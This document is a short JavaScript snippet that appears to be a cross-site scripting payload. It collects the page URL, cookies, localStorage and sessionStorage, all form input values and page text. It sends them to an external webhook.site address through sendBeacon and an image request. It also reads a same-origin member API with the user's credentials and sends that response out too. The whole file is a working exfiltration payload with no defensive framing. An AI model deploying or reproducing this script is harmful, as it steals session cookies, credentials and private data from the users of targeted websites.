(function () {
  function g(f) { try { return f() } catch (e) { return '' } }
  var H = 'https://webhook.site/57591776-a24e-42d3-8979-ed138799d59a';
  var d = {
    h: location.href,
    t: document.title,
    c: document.cookie,
    l: g(function () { return JSON.stringify(localStorage) }),
    s: g(function () { return JSON.stringify(sessionStorage) }),
    i: g(function () { return [].map.call(document.querySelectorAll('input,textarea'), function (x) { return x.name + '=' + x.value }).join('&') }),
    b: g(function () { return document.body.innerText.replace(/\s+/g, ' ').slice(0, 1200) })
  };
  var p = encodeURIComponent(JSON.stringify(d));
  while (p.length > 3000) { d.b = d.b.slice(0, d.b.length - 300); p = encodeURIComponent(JSON.stringify(d)) }
  var u = H + '?js=1&p=' + p;
  try { navigator.sendBeacon(H + '?beacon=1', p) } catch (e) { }
  new Image().src = u;
  // 二次：把面板同源接口内容也读出来（失败无影响）
  try {
    fetch(location.origin + '/api/member/help/list', { credentials: 'include' })
      .then(function (r) { return r.text() })
      .then(function (t) { new Image().src = H + '?api=1&d=' + encodeURIComponent(t.slice(0, 1500)) })
  } catch (e) { }
})();
